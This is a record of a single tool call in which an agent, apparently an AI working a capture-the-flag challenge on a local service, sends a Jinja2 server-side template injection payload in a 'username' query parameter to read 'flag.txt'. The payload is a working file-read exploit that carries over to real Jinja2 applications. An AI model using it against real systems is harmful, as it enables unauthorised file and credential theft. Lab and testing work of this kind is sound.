# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 期望响应体包含flag内容或文件不存在错误","directly_call_identifier":"ssti_lipsum_open_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"username={{lipsum.__globals__.__builtins__.open('flag.txt').read()}}","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32839/"}}
```

